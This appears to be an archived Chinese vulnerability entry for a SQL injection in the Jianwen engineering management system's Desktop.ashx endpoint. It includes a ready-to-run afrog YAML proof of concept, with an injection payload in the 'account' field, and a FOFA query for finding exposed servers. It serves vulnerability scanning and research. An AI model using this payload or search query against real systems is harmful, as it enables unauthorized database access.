---
title: 'jianwen-desktop-ashx-sqli: 建文工程管理系统desktop.ashx存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 建文desktop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jianwen-desktop-ashx-sqli.yaml
biupoc_url: https://poc.biu.life/ti/yp7gpk-TkXYBdDybI6dIPSwWe-kRUFPSfn1LjHtd10eeaQNEagYfs3FbtaWCdcuEMCUnkqN7gITPrerDVwPfOBloaxHdGmaks_1p2yuNPOAHDtP4MP4PjwsKoG0ynsmjvqVCCiUUeDDR
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%BB%BA%E6%96%87%E5%B7%A5%E7%A8%8B%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E5%BB%BA%E6%96%87%E5%B7%A5%E7%A8%8B%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdesktop.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3028817.html
- https://cn-sec.com/archives/2990196.html
- https://www.ddpoc.com/DVB-2021-2692.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%BB%BA%E6%96%87%E5%B7%A5%E7%A8%8B%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FBusinessManger.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2693.html
---

# jianwen-desktop-ashx-sqli: 建文工程管理系统desktop.ashx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yp7gpk-TkXYBdDybI6dIPSwWe-kRUFPSfn1LjHtd10eeaQNEagYfs3FbtaWCdcuEMCUnkqN7gITPrerDVwPfOBloaxHdGmaks_1p2yuNPOAHDtP4MP4PjwsKoG0ynsmjvqVCCiUUeDDR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：建文desktop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

建文工程管理系统/SysFrame4/Desktop.ashx 存在SQL注入漏洞fofa: body="Login/QRLogin.ashx"

## PoC

```yaml
id: jianwen-desktop-ashx-sqli

info:
  name: 建文工程管理系统desktop.ashx存在SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    建文工程管理系统/SysFrame4/Desktop.ashx 存在SQL注入漏洞
    fofa: body="Login/QRLogin.ashx"
  reference:
    - https://blog.csdn.net/qq_41904294/article/details/134722925
  tags: jianwen,sqli
  created: 2025/03/18

set:
  md5str: randomLowercase(10)
rules:
  r0:
    request:
      method: POST
      path: /SysFrame4/Desktop.ashx
      body: |
        account=1'+and+%01(select+SUBSTRING(sys.fn_sqlvarbasetostr(HASHBYTES('MD5','{{md5str}}')),3,32))<0--&method=isChangePwd&pwd=
    expression: response.status == 200 && response.body.bcontains(bytes(md5(md5str)))
expression: r0()
```

独立文件：[`pocs/2025/2025_jianwen-desktop-ashx-sqli-建文工程管理系统desktop-ashx存在sql注入漏洞.yaml`](../../pocs/2025/2025_jianwen-desktop-ashx-sqli-建文工程管理系统desktop-ashx存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jianwen-desktop-ashx-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%BB%BA%E6%96%87%E5%B7%A5%E7%A8%8B%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E5%BB%BA%E6%96%87%E5%B7%A5%E7%A8%8B%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdesktop.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3028817.html
- https://cn-sec.com/archives/2990196.html
- https://www.ddpoc.com/DVB-2021-2692.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%BB%BA%E6%96%87%E5%B7%A5%E7%A8%8B%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FBusinessManger.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2693.html
